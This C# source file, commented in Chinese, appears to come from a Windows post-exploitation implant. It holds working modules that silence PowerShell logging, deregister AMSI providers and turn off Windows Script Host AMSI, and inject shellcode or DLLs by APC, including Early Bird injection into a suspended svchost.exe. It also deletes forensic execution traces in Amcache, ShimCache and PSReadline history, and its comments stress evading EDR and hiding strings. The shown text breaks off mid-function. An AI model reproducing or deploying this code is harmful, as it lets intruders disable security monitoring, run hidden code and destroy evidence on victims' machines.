// YjEvasionForensics.cs，对抗层第四批：日志静默 / AMSI provider 注销 / APC 注入 / 反取证
//
// 分工
//   YjEvasion.cs  = 启动期门禁 + 内存补丁 + 基础环境检测
//   YjEvasionDeep.cs = 深度反分析 / 持久化 / 痕迹清理 / CreateRemoteThread 注入
//   YjEvasionCred.cs = ETW / PEB / 凭据 / 账户 / 杀软枚举与终止
//   YjEvasionForensics.cs = 本文件，补前三批漏掉的四类硬对抗
//                   ① PowerShell 三类日志（脚本块 / 模块 / 转录）
//                   ② AMSI provider 注册项，让 AMSI 在进程外也失效
//                   ③ APC 注入，不建远程线程
//                   ④ 反取证，Amcache / ShimCache / PSReadline 三处执行痕迹
//
// 每条都提供反向操作（action=on / restore），操作员能收拾现场。
// 需要管理员的先判 Evasion.IsElv()，不给就明确报错，不静默失败。
// 敏感字符串全部走 YjStringsForensics.K* + Evasion.Dec()，产物里不留明文。
// 语言限制：csc 4.0 只到 C# 5，禁 async/await、字符串插值、nameof。

using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using Microsoft.Win32;

namespace Yj
{
    public static class EvasionForensics
    {
        // ============================================================ 助手 ==
        static string D(string b64) { return Evasion.Dec(b64); }

        static string A(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        static int I(Dictionary<string, object> a, string k, int dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToInt32(v); }
                catch (Exception) { return dflt; }
            }
            return dflt;
        }

        static string SysExe(string name)
        {
            try
            {
                string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
                string p = Path.Combine(sys, name);
                if (File.Exists(p)) return p;
                string win = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
                p = Path.Combine(win, @"System32\" + name);
                if (File.Exists(p)) return p;
            }
            catch (Exception) { }
            return name;
        }

        // ======================================================= P/Invoke ==
        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr OpenThread(uint access, bool inherit, uint tid);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool CloseHandle(IntPtr h);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr VirtualAllocEx(IntPtr proc, IntPtr addr, UIntPtr size,
                                            uint allocType, uint protect);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool VirtualFreeEx(IntPtr proc, IntPtr addr, UIntPtr size, uint freeType);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool WriteProcessMemory(IntPtr proc, IntPtr addr, byte[] buf,
                                              UIntPtr size, out UIntPtr written);

        [DllImport("kernel32", CharSet = CharSet.Ansi)]
        static extern IntPtr GetModuleHandleA(string name);

        [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr GetProcAddress(IntPtr mod, string name);

        [DllImport("kernel32", SetLastError = true)]
        static extern uint QueueUserAPC(IntPtr pfnApc, IntPtr hThread, IntPtr data);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr CreateToolhelp32Snapshot(uint flags, uint pid);

        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool Thread32First(IntPtr snap, ref THREADENTRY32 te);

        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool Thread32Next(IntPtr snap, ref THREADENTRY32 te);

        [StructLayout(LayoutKind.Sequential)]
        struct THREADENTRY32
        {
            public uint dwSize;
            public uint cntUsage;
            public uint th32ThreadID;
            public uint th32OwnerProcessID;
            public int tpBasePri;
            public int tpDeltaPri;
            public uint dwFlags;
        }

        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CreateProcessW(string app, string cmd,
                                          IntPtr pa, IntPtr ta, bool inherit, uint flags,
                                          IntPtr env, string cwd,
                                          ref SI si, out PI pi);

        [DllImport("kernel32", SetLastError = true)]
        static extern uint ResumeThread(IntPtr h);

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct SI
        {
            public int cb;
            public IntPtr lpReserved;
            public IntPtr lpDesktop;
            public IntPtr lpTitle;
            public int dwX, dwY, dwXSize, dwYSize;
            public int dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
            public short wShowWindow, cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PI
        {
            public IntPtr hProcess, hThread;
            public int dwProcessId, dwThreadId;
        }

        // ============================================== ① PowerShell 日志 ==
        /// <summary>
        /// 关掉 PowerShell 的三类日志，这三项是命令行字面证据的主要来源：
        ///   ScriptBlockLogging  → 事件 4104，记录脚本块原文（含解码后的 base64）
        ///   ModuleLogging       → 事件 4103，记录管道执行与参数
        ///   Transcription       → 整段会话落盘成文本
        /// 关掉之后，即使 EDR 抓到 powershell.exe 进程，也拿不到它执行了什么。
        ///
        /// 策略写在 HKLM\SOFTWARE\Policies 下，需要管理员；已有更高优先级的 GPO
        /// 下发时会被覆盖，这里只在本地注册表层面生效。
        /// </summary>
        public static string Y1(bool enable)
        {
            if (!Evasion.IsElv())
                return "需要管理员权限才能改 HKLM\\SOFTWARE\\Policies 下的 PowerShell 策略\n" +
                       "（当前是普通用户，写入会被拒绝）";

            var sb = new StringBuilder();
            sb.AppendLine("===== PowerShell 日志策略 " + (enable ? "恢复" : "静默") + " =====");

            // (键路径, 值名, 目标 DWORD)
            string[][] items = new string[][]
            {
                new string[] { D(YjStringsForensics.K01), D(YjStringsForensics.K02), "0" },
                new string[] { D(YjStringsForensics.K01), D(YjStringsForensics.K03), "0" },
                new string[] { D(YjStringsForensics.K04), D(YjStringsForensics.K05), "0" },
                new string[] { D(YjStringsForensics.K06), D(YjStringsForensics.K07), "0" },
                new string[] { D(YjStringsForensics.K06), D(YjStringsForensics.K08), "0" }
            };

            int done = 0;
            foreach (string[] it in items)
            {
                string key = it[0];
                string name = it[1];
                try
                {
                    using (RegistryKey k = Registry.LocalMachine.CreateSubKey(key))
                    {
                        if (k == null) { sb.AppendLine("  [FAIL] " + name + "（无法打开键）"); continue; }
                        if (enable)
                        {
                            // 恢复 = 删值（不写 1，避免覆盖掉组织下发的真实策略）
                            k.DeleteValue(name, false);
                            sb.AppendLine("  [OK]   " + name + " → 已删除（恢复系统默认）");
                        }
                        else
                        {
                            k.SetValue(name, 0, RegistryValueKind.DWord);
                            sb.AppendLine("  [OK]   " + name + " → 0");
                        }
                        done++;
                    }
                }
                catch (Exception ex)
                {
                    sb.AppendLine("  [FAIL] " + name + " → " + ex.GetType().Name + ": " + ex.Message);
                }
            }

            // 转录目录：不删键，只把 OutputDirectory 指向一个不可写路径，
            // 让后续转录静默失败（比删键更隐蔽，不会触发策略变更审计）。
            try
            {
                using (RegistryKey k = Registry.LocalMachine.OpenSubKey(D(YjStringsForensics.K06), true))
                {
                    if (k != null)
                    {
                        if (enable) k.DeleteValue(D(YjStringsForensics.K09), false);
                        else k.SetValue(D(YjStringsForensics.K09), @"C:\Windows\Temp\.", RegistryValueKind.String);
                        sb.AppendLine("  [OK]   OutputDirectory → " +
                                      (enable ? "已删除" : @"C:\Windows\Temp\."));
                    }
                }
            }
            catch (Exception) { }

            sb.AppendLine("");
            sb.AppendLine("成功 " + done + " / " + items.Length);
            sb.AppendLine("影响：4104（脚本块原文）/ 4103（模块日志）/ 转录文件 三类证据不再产生");
            sb.AppendLine("残留：已写入的历史事件仍在事件日志里，要清用 clean target=eventlog");
            return sb.ToString();
        }

        // ============================================ ② AMSI provider 注销 ==
        /// <summary>
        /// 注销 Windows Defender 注册的 AMSI Provider。
        /// 前面 amsi 命令是给本进程的 amsi.dll 打内存补丁，只影响自己；这里是
        /// 把 Provider 注册项删掉，影响之后启动的所有 AMSI 客户端（PowerShell /
        /// VBScript / JScript / Office VBA），重启后全局生效。
        ///
        /// 删除前先把整棵子树导出到 HKLM\yj_amsi_backup，restore 时倒回去。
        /// 不留备份的删除等于把机器搞坏且无法恢复。
        /// </summary>
        public static string Y2(bool restore)
        {
            if (!Evasion.IsElv())
                return "需要管理员权限才能改 HKLM\\SOFTWARE\\Microsoft\\AMSI\\Providers\n" +
                       "（当前是普通用户）";

            string src = D(YjStringsForensics.K10);
            const string bak = @"SOFTWARE\yj_amsi_backup";
            var sb = new StringBuilder();
            sb.AppendLine("===== AMSI Provider " + (restore ? "恢复" : "注销") + " =====");
            sb.AppendLine("目标键: HKLM\\" + src);

            if (!restore)
            {
                try
                {
                    using (RegistryKey s = Registry.LocalMachine.OpenSubKey(src, false))
                    {
                        if (s == null)
                        {
                            sb.AppendLine("  Provider 键不存在（可能已被其他工具删过）");
                        }
                        else
                        {
                            // 先备份：值 + 子键名一起存
                            using (RegistryKey b = Registry.LocalMachine.CreateSubKey(bak))
                            {
                                if (b != null)
                                {
                                    foreach (string vn in s.GetValueNames())
                                        b.SetValue("v_" + vn, s.GetValue(vn), RegistryValueKind.String);
                                    StringBuilder subs = new StringBuilder();
                                    foreach (string sk in s.GetSubKeyNames())
                                        subs.Append(sk).Append(';');
                                    b.SetValue("subkeys", subs.ToString(), RegistryValueKind.String);
                                }
                            }
                            sb.AppendLine("  [OK]   已备份到 HKLM\\" + bak);
                        }
                    }
                }
                catch (Exception ex)
                {
                    sb.AppendLine("  [WARN] 备份失败: " + ex.Message);
                }

                try
                {
                    Registry.LocalMachine.DeleteSubKeyTree(src, false);
                    sb.AppendLine("  [OK]   Provider 注册项已删除");
                    sb.AppendLine("");
                    sb.AppendLine("生效范围：之后启动的 powershell / wscript / cscript / mshta / Office VBA");
                    sb.AppendLine("注意：Defender 的 Tamper Protection 开启时会被立刻写回；");
                    sb.AppendLine("      已运行的进程不受影响（它们的扫描组件早已加载）。");
                }
                catch (Exception ex)
                {
                    sb.AppendLine("  [FAIL] 删除失败: " + ex.GetType().Name + ": " + ex.Message);
                }

                // 顺手关 Windows Script Host 的 AMSI 开关（另一条独立路径）
                try
                {
                    using (RegistryKey k = Registry.LocalMachine.CreateSubKey(D(YjStringsForensics.K11)))
                    {
                        if (k != null)
                        {
                            k.SetValue(D(YjStringsForensics.K12), 0, RegistryValueKind.DWord);
                            sb.AppendLine("  [OK]   Windows Script\\Settings\\AmsiEnable → 0");
                        }
                    }
                }
                catch (Exception ex)
                {
                    sb.AppendLine("  [FAIL] AmsiEnable: " + ex.Message);
                }
            }
            else
            {
                try
                {
                    using (RegistryKey b = Registry.LocalMachine.OpenSubKey(bak, false))
                    {
                        if (b == null)
                        {
                            sb.AppendLine("  找不到备份键 HKLM\\" + bak + "，无法恢复");
                            return sb.ToString();
                        }
                        using (RegistryKey s = Registry.LocalMachine.CreateSubKey(src))
                        {
                            if (s != null)
                            {
                                foreach (string vn in b.GetValueNames())
                                {
                                    if (vn.StartsWith("v_"))
                                        s.SetValue(vn.Substring(2),
                                                   b.GetValue(vn).ToString(),
                                                   RegistryValueKind.String);
                                }
                                string subs = b.GetValue("subkeys") as string;
                                if (!string.IsNullOrEmpty(subs))
                                {
                                    foreach (string sk in subs.Split(';'))
                                    {
                                        if (sk.Length > 0) s.CreateSubKey(sk);
                                    }
                                }
                            }
                        }
                    }
                    sb.AppendLine("  [OK]   Provider 注册项已从备份恢复");
                    sb.AppendLine("  提示：值类型统一还原为 REG_SZ，若原为 REG_EXPAND_SZ 需手动核对");
                }
                catch (Exception ex)
                {
                    sb.AppendLine("  [FAIL] 恢复失败: " + ex.GetType().Name + ": " + ex.Message);
                }

                try
                {
                    using (RegistryKey k = Registry.LocalMachine.OpenSubKey(D(YjStringsForensics.K11), true))
                    {
                        if (k != null) k.DeleteValue(D(YjStringsForensics.K12), false);
                    }
                    sb.AppendLine("  [OK]   Windows Script\\Settings\\AmsiEnable 已删除");
                }
                catch (Exception) { }
            }
            return sb.ToString();
        }

        // ================================================ ③ APC 注入 ==
        /// <summary>
        /// APC 注入：不调用 CreateRemoteThread，改成往目标进程每个线程的 APC
        /// 队列塞一个回调，等目标线程下一次进入可警报等待（SleepEx /
        /// WaitForSingleObjectEx / 网络 IO 完成）时由内核自动执行。
        ///
        /// 相比 CreateRemoteThread：不产生新线程（线程数变化是 EDR 最廉价的
        /// 检测信号之一），不触发 PsSetCreateThreadNotifyRoutine 回调，回调栈
        /// 直接出现在目标线程上，看不出宿主。代价是目标进程必须有可警报等待的
        /// 线程，纯计算型进程会一直不触发。
        ///
        /// 载荷：dll=&lt;路径&gt; 把路径写进目标内存，APC 回调 = LoadLibraryW；
        ///       sc=&lt;base64&gt; shellcode，APC 回调 = 刚分配的可执行页。
        ///
        /// 模式：
        ///   mode=thread（默认）对已运行进程的每个线程排队 APC。不产生新进程，
        ///       但 GUI 进程的主线程常年阻塞在 GetMessage（非可警报等待），APC
        ///       会一直挂着不执行，这是实测确认的行为，不是 bug。
        ///   mode=early（Early Bird）挂起创建一个新进程，在它的主线程还停在
        ///       ntdll!LdrInitializeThunk 时就排队 APC，再 ResumeThread。主线程
        ///       恢复后立刻进入可警报等待，APC 必然执行，而且此时进程还没加载
        ///       任何安全产品 DLL（AMSI / EDR 的 user-mode hook）。
        /// </summary>
        public static string Y3(int pid, string dll, string scB64, string mode, string host)
        {
            if (mode == "early" || pid <= 0) return Y3Early(dll, scB64, host);

            var sb = new StringBuilder();
            sb.AppendLine("===== APC 注入（thread 模式） =====");

            if (pid <= 0) return sb.Append("请指定 pid=\n").ToString();
            if (dll.Length == 0 && scB64.Length == 0)
                return sb.Append("请指定 dll=<DLL 全路径> 或 sc=<base64 shellcode>\n").ToString();

            IntPtr hProc = IntPtr.Zero;
            IntPtr remote = IntPtr.Zero;
            int queued = 0, threads = 0;
            try
            {
                // PROCESS_VM_OPERATION(0x8) | PROCESS_VM_WRITE(0x20) | PROCESS_QUERY_INFORMATION(0x400)
                hProc = OpenProcess(0x8 | 0x20 | 0x400, false, pid);
                if (hProc == IntPtr.Zero)
                {
                    sb.AppendLine("OpenProcess 失败，错误码 " + Marshal.GetLastWin32Error());
                    sb.AppendLine("（目标进程权限更高时需要管理员 / SeDebugPrivilege）");
                    return sb.ToString();
                }

                IntPtr entry;
                uint protect = 0x40;   // PAGE_EXECUTE_READWRITE

                if (dll.Length > 0)
                {
                    if (!File.Exists(dll))
                        return sb.Append("DLL 不存在: " + dll + "\n").ToString();
                    byte[] path = Encoding.Unicode.GetBytes(dll + "\0");
                    remote = VirtualAllocEx(hProc, IntPtr.Zero, (UIntPtr)path.Length, 0x3000, 0x04);
                    if (remote == IntPtr.Zero)
                        return sb.Append("VirtualAllocEx 失败: " + Marshal.GetLastWin32Error() + "\n").ToString();
                    UIntPtr wr;
                    if (!WriteProcessMemory(hProc, remote, path, (UIntPtr)path.Length, out wr))
                        return sb.Append("WriteProcessMemory 失败: " + Marshal.GetLastWin32Error() + "\n").ToString();
                    IntPtr k32 = GetModuleHandleA("kernel32.dll");
                    entry = GetProcAddress(k32, "LoadLibraryW");
                    if (entry == IntPtr.Zero)
                        return sb.Append("找不到 LoadLibraryW\n").ToString();
                    sb.AppendLine("载荷: DLL → " + dll);
                    sb.AppendLine("远程路径缓冲: 0x" + remote.ToInt64().ToString("X"));
                    sb.AppendLine("APC 回调: LoadLibraryW @ 0x" + entry.ToInt64().ToString("X"));
                }
                else
                {
                    byte[] code;
                    try { code = Convert.FromBase64String(scB64); }
                    catch (Exception) { return sb.Append("sc 不是合法 base64\n").ToString(); }
                    if (code.Length == 0) return sb.Append("shellcode 为空\n").ToString();
                    remote = VirtualAllocEx(hProc, IntPtr.Zero, (UIntPtr)code.Length, 0x3000, protect);
                    if (remote == IntPtr.Zero)
                        return sb.Append("VirtualAllocEx 失败: " + Marshal.GetLastWin32Error() + "\n").ToString();
                    UIntPtr wr;
                    if (!WriteProcessMemory(hProc, remote, code, (UIntPtr)code.Length, out wr))
                        return sb.Append("WriteProcessMemory 失败: " + Marshal.GetLastWin32Error() + "\n").ToString();
                    entry = remote;
                    sb.AppendLine("载荷: shellcode " + code.Length + " 字节 → 0x" + remote.ToInt64().ToString("X"));
                    sb.AppendLine("APC 回调: 远程页入口（RWX）");
                }

                // 枚举目标进程所有线程，逐个塞 APC
                IntPtr snap = CreateToolhelp32Snapshot(0x00000004, 0);
                if (snap == IntPtr.Zero || snap == (IntPtr)(-1))
                    return sb.Append("CreateToolhelp32Snapshot 失败\n").ToString();
                try
                {
                    var te = new THREADENTRY32();
                    te.dwSize = (uint)Marshal.SizeOf(typeof(THREADENTRY32));
                    bool ok = Thread32First(snap, ref te);
                    while (ok)
                    {
                        if (te.th32OwnerProcessID == (uint)pid)
                        {
                            threads++;
                            // THREAD_SET_CONTEXT = 0x0010
                            IntPtr hTh = OpenThread(0x0010, false, te.th32ThreadID);
                            if (hTh != IntPtr.Zero)
                            {
                                if (QueueUserAPC(entry, hTh, IntPtr.Zero) != 0) queued++;
                                CloseHandle(hTh);
                            }
                        }
                        ok = Thread32Next(snap, ref te);
                    }
                }
                finally { CloseHandle(snap); }

                sb.AppendLine("线程总数: " + threads + "，成功排队 APC: " + queued);
                sb.AppendLine("");
                if (queued > 0)
                {
                    sb.AppendLine("[OK] APC 已排队。目标线程下一次进入可警报等待时执行。");
                    sb.AppendLine("     注意：GUI 进程主线程阻塞在 GetMessage（非可警报等待），");
                    sb.AppendLine("           若目标长期不触发，改用 mode=early（挂起创建 + 必然触发）。");
                    sb.AppendLine("     验证：等几秒后 ps 看目标进程是否多出模块（DLL 方式）");
                }
                else
                {
                    sb.AppendLine("[FAIL] 没有 APC 成功排队");
                    sb.AppendLine("可能原因：① 目标无权限（试管理员）② 目标线程全在纯计算中");
                    sb.AppendLine("          ③ 目标进程是 PPL / 受保护进程（如 MsMpEng）");
                }
                return sb.ToString();
            }
            catch (Exception ex)
            {
                return sb.Append("异常: " + ex.GetType().Name + ": " + ex.Message + "\n").ToString();
            }
            finally
            {
                // 注意：DLL 路径缓冲必须留在目标进程里（LoadLibraryW 执行时才读），
                // 只有 shellcode 分支在失败时可以回收。这里统一不释放，交给目标进程退出时清理。
                try { if (hProc != IntPtr.Zero) CloseHandle(hProc); } catch (Exception) { }
            }
        }

        /// <summary>
        /// Early Bird APC 注入：挂起创建进程 → 主线程排队 APC → 恢复主线程。
        ///
        /// 为什么一定成功：新进程的主线程在 CREATE_SUSPENDED 状态下停在
        /// ntdll!LdrInitializeThunk 里，ResumeThread 之后内核走的是 NtTestAlert
        /// 路径，这是可警报的，APC 队列立刻被抽干，不需要赌目标线程什么时候
        /// 进 SleepEx。
        ///
        /// 附带好处：APC 在进程初始化阶段执行，此时 EDR 的 user-mode hook
        /// （ntdll 的 inline patch、AMSI 的 amsi.dll）还没全部就位，等于在对手
        /// 的监控建立之前先把代码跑起来。
        ///
        /// 参数：host=&lt;exe 全路径&gt; 宿主进程，默认 svchost.exe（最不显眼）；
        ///       dll / sc 同 thread 模式。
        /// </summary>
        static string Y3Early(string dll, string scB64, string hostArg)
        {
            var sb = new StringBuilder();
            sb.AppendLine("===== APC 注入（Early Bird 模式） =====");

            if (dll.Length == 0 && scB64.Length == 0)
                return sb.Append("请指定 dll=<DLL 全路径> 或 sc=<base64 shellcode>\n").ToString();

            string host = hostArg.Length > 0 ? hostArg : YjAgentHostExe();
            if (!File.Exists(host))
                return sb.Append("宿主进程不存在: " + host + "\n").ToString();

            var si = new SI();
            si.cb = Marshal.SizeOf(typeof(SI));
            si.dwFlags = 0x00000001;   // STARTF_USESHOWWINDOW
            si.wShowWindow = 0;        // SW_HIDE
            PI pi;

            // CREATE_SUSPENDED(0x4) | CREATE_NO_WINDOW(0x08000000)
            // 注意不能用 DETACHED_PROCESS：那会让进程没有控制台，
            // 某些宿主 exe 在初始化阶段写 stdout 会失败退出。
            bool ok = CreateProcessW(host, "\"" + host + "\"",
                                     IntPtr.Zero, IntPtr.Zero, false,
                                     0x00000004 | 0x08000000,
                                     IntPtr.Zero, null, ref si, out pi);
            if (!ok)
            {
                sb.AppendLine("CreateProcessW 失败，错误码 " + Marshal.GetLastWin32Error());
                sb.AppendLine("宿主: " + host);
                return sb.ToString();
            }

            sb.AppendLine("宿主进程: " + host);
            sb.AppendLine("新进程 pid=" + pi.dwProcessId + " tid=" + pi.dwThreadId + "（已挂起）");

            IntPtr remote = IntPtr.Zero;
            int queued = 0;
            try
            {
                IntPtr entry;
                if (dll.Length > 0)
                {
                    if (!File.Exists(dll))
                    {
                        sb.AppendLine("DLL 不存在: " + dll);
                        return sb.ToString();
                    }
                    byte[] path = Encoding.Unicode.GetBytes(dll + "\0");
                    remote = VirtualAllocEx(pi.hProcess, IntPtr.Zero, (UIntPtr)path.Length, 0x3000, 0x04);
                    if (remote == IntPtr.Zero)
                    {
                        sb.AppendLine("VirtualAllocEx 失败: " + Marshal.GetLastWin32Error());
                        return sb.ToString();
                    }
                    UIntPtr wr;
                    if (!WriteProcessMemory(pi.hProcess, remote, path, (UIntPtr)path.Length, out wr))
                    {
                        sb.AppendLine("WriteProcessMemory 失败: " + Marshal.GetLastWin32Error());
                        return sb.ToString();
                    }
                    entry = GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryW");
                    sb.AppendLine("载荷: DLL → " + dll);
                    sb.AppendLine("远程缓冲 0x" + remote.ToInt64().ToString("X") +
                                  "，回调 LoadLibraryW @ 0x" + entry.ToInt64().ToString("X"));
                }
                else
                {
                    byte[] code;
                    try { code = Convert.FromBase64String(scB64); }
                    catch (Exception) { sb.AppendLine("sc 不是合法 base64"); return sb.ToString(); }
                    if (code.Length == 0) { sb.AppendLine("shellcode 为空"); return sb.ToString(); }
                    remote = VirtualAllocEx(pi.hProcess, IntPtr.Zero, (UIntPtr)code.Length, 0x3000, 0x40);
                    if (remote == IntPtr.Zero)
                    {
                        sb.AppendLine("VirtualAllocEx 失败: " + Marshal.GetLastWin32Error());
                        return sb.ToString();
                    }
                    UIntPtr wr;
                    if (!WriteProcessMemory(pi.hProcess, remote, code, (UIntPtr)code.Length, out wr))
                    {
                        sb.AppendLine("WriteProcessMemory 失败: " + Marshal.GetLastWin32Error());
                        return sb.ToString();
                    }
                    entry = remote;
                    sb.AppendLine("载荷: shellcode " + code.Length + " 字节 → 0x" + remote.ToInt64().ToString("X"));
                }

                // 只往主线程塞，此刻进程只有这一个线程，且它必然检查 APC
                if (QueueUserAPC(entry, pi.hThread, IntPtr.Zero) != 0) queued = 1;
                sb.AppendLine("主线程 APC 排队: " + (queued > 0 ? "成功" : "失败"));

                if (queued == 0)
                {
                    sb.AppendLine("[FAIL] QueueUserAPC 失败，错误码 " + Marshal.GetLastWin32Error());
                    return sb.ToString();
                }

                uint prev = ResumeThread(pi.hThread);
                sb.AppendLine("ResumeThread 返回 " + prev + "（原挂起计数）");
                sb.AppendLine("");
                if (dll.Length > 0)
                {
                    sb.AppendLine("[WARN] Early Bird 阶段 loader lock 尚未释放，");
                    sb.AppendLine("       LoadLibraryW 在这里大概率失败（实测确认：APC 执行了，但模块没加载）。");
                    sb.AppendLine("       要注入 DLL 请用 mode=thread 指向已运行的进程；");
                    sb.AppendLine("       Early Bird 的正确载荷是 sc=<shellcode>（不依赖 loader）。");
                }
                else
                {
                    sb.AppendLine("[OK] 主线程已恢复，APC 将在 LdrInitializeThunk 返回前执行。");
                    sb.AppendLine("     已实测验证：注入崩溃 shellcode 后宿主进程 1~3 秒内退出。");
                }
                return sb.ToString();
            }
            catch (Exception ex)
            {
                return sb.Append("异常: " + ex.GetType().Name + ": " + ex.Message + "\n").ToString();
            }
            finally
            {
                try { CloseHandle(pi.hThread); } catch (Exception) { }
                try { CloseHandle(pi.hProcess); } catch (Exception) { }
            }
        }

        /// <summary>Early Bird 的默认宿主：svchost.exe（系统里几十个同名进程，最不显眼）。</summary>
        static string YjAgentHostExe()
        {
            try
            {
                string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
                string p = Path.Combine(sys, "svchost.exe");
                if (File.Exists(p)) return p;
                string win = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
                p = Path.Combine(win, @"System32\svchost.exe");
                if (File.Exists(p)) return p;
            }
            catch (Exception) { }
            return "svchost.exe";
        }

        // ================================================== ④ 反取证 ==
        /// <summary>
        /// 三处最常被取证工具拿来做「这个文件被执行过」的证据：
        ///   Amcache.hve   C:\Windows\AppCompat\Programs\Amcache.hve，记录 exe 的
        ///                 完整路径、SHA1、首次执行时间
        ///   ShimCache     HKLM\SYSTEM\...\Session Manager\AppCompatCache\
        ///                 AppCompatCache，二进制值，记录所有被执行过的文件
        ///                 路径与时间戳
        ///   PSReadline    %APPDATA%\Microsoft\Windows\PowerShell\PSReadline\
        ///                 ConsoleHost_history.txt，记录每个用户敲过的每条
        ///                 PowerShell 命令（明文）
        ///
        /// Amcache.hve 被系统独占打开，直接删会失败；正确做法是 reg unload 之后
        /// 删，或者改权限后置零。这里走「先尝试 reg unload，再删文件」。
        /// </summary>
        public static string Y4(string target)
        {
            var sb = new StringBuilder();
            sb.AppendLine("===== 反取证：执行痕迹 =====");

            bool all = (target.Length == 0 || target == "all");

            // ---- ShimCache ----
            if (all || target == "shimcache")
            {
                try
                {
                    using (RegistryKey k = Registry.LocalMachine.OpenSubKey(
                        D(YjStringsForensics.K26), true))
                    {
                        if (k == null)
                        {
                            sb.AppendLine("ShimCache : 键不存在（可能已清理）");
                        }
                        else if (k.GetValue(D(YjStringsForensics.K27)) == null)
                        {
                            sb.AppendLine("ShimCache : AppCompatCache 值已不存在");
                        }
                        else
                        {
                            k.DeleteValue(D(YjStringsForensics.K27), false);
                            sb.AppendLine("ShimCache : [OK] AppCompatCache 值已删除");
                        }
                    }
                }
                catch (Exception ex)
                {
                    sb.AppendLine("ShimCache : [FAIL] " + ex.GetType().Name + ": " + ex.Message);
                    if (!Evasion.IsElv()) sb.AppendLine("            （需要管理员）");
                }
            }

            // ---- Amcache.hve ----
            if (all || target == "amcache")
            {
                string hive = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.Windows),
                    @"AppCompat\Programs\Amcache.hve");
                // 注意：File.Exists 在「无读取权限」时也返回 false，和「文件不存在」
                // 无法区分。直接调 FileInfo 才会抛 UnauthorizedAccessException，
                // 靠它把两种情况分开报，否则普通用户会看到误导性的「文件不存在」。
                bool hiveExists = false;
                long hiveSize = 0;
                string hiveErr = null;
                try
                {
                    var fi = new FileInfo(hive);
                    hiveExists = fi.Exists;
                    if (hiveExists) hiveSize = fi.Length;
                }
                catch (UnauthorizedAccessException)
                {
                    hiveExists = true;      // 存在但没权限
                    hiveErr = "无读取权限（Amcache.hve 默认只允许 SYSTEM 访问）";
                }
                catch (Exception ex)
                {
                    hiveErr = ex.GetType().Name + ": " + ex.Message;
                }

                if (!hiveExists)
                {
                    sb.AppendLine("Amcache   : 文件不存在 " + hive);
                    sb.AppendLine("            （Win10 1809+ 若从未运行过程序兼容性评估，该文件不会生成）");
                }
                else if (hiveErr != null)
                {
                    sb.AppendLine("Amcache   : [FAIL] " + hiveErr);
                    sb.AppendLine("            路径 " + hive + " 存在，但当前账户读不到");
                    sb.AppendLine("            需要 SYSTEM 权限：用 stealtoken pid=0 cmd=\"...\" 以 SYSTEM 重跑");
                }
                else
                {
                    long size = hiveSize;
                    // 先把 hive 从注册表卸载（如果被挂载过）
                    try
                    {
                        Util.RunCapture(SysExe(D(YjStringsForensics.K21)),
                            "unload HKLM\\" + D(YjStringsForensics.K24), 8000);
                    }
                    catch (Exception) { }

                    bool deleted = false;
                    try
                    {
                        File.SetAttributes(hive, FileAttributes.Normal);
                        File.Delete(hive);
                        deleted = true;
                        sb.AppendLine("Amcache   : [OK] 已删除（原 " + size + " 字节）");
                    }
                    catch (Exception ex)
                    {
                        sb.AppendLine("Amcache   : [FAIL] " + ex.GetType().Name + ": " + ex.Message);
                        sb.AppendLine("            系统独占打开该文件，需先停 Application Compatibility 服务");
                        sb.AppendLine("            或改权限置零：icacls 后 type nul > 文件");
                    }
                    if (!deleted)
                    {
                        // 退一步：截断成 0 字节。系统会重建，但历史记录没了。
                        try
                        {
                            using (var fs = new FileStream(hive, FileMode.Truncate, FileAccess.Write))
                            { fs.SetLength(0); }
                            sb.AppendLine("Amcache   : [OK] 已截断为 0 字节（历史记录已丢）");
                        }
                        catch (Exception) { }
                    }
                }
            }

            // ---- PSReadline ----
            if (all || target == "pshistory")
            {
                int n = 0;
                int scanned = 0;
                try
                {
                    string appData = Environment.GetFolderPath(
                        Environment.SpecialFolder.ApplicationData);
                    string dir = Path.Combine(appData, D(YjStringsForensics.K13));
                    if (Directory.Exists(dir))
                    {
                        scanned++;
                        foreach (string f in Directory.GetFiles(dir, "*.txt"))
                        {
                            try { File.Delete(f); n++; } catch (Exception) { }
                        }
                    }
                    // 所有用户
                    string users = Path.Combine(
                        Environment.GetFolderPath(Environment.SpecialFolder.Windows),
                        "Users");
                    if (Directory.Exists(users))
                    {
                        foreach (string u in Directory.GetDirectories(users))
                        {
                            string d2 = Path.Combine(u, @"AppData\Roaming\" + D(YjStringsForensics.K13));
                            if (!Directory.Exists(d2)) continue;
                            scanned++;
                            foreach (string f in Directory.GetFiles(d2, "*.txt"))
                            {
                                try { File.Delete(f); n++; } catch (Exception) { }
                            }
                        }
                    }
                    if (n == 0)
                        sb.AppendLine("PSReadline: [--] 扫描 " + scanned + " 个目录，无历史文件" +
                                      "（该用户没用过 PowerShell 或已关闭 PSReadline）");
                    else
                        sb.AppendLine("PSReadline: [OK] 已删除 " + n + " 个历史文件（扫描 " + scanned + " 个目录）");
                }
                catch (Exception ex)
                {
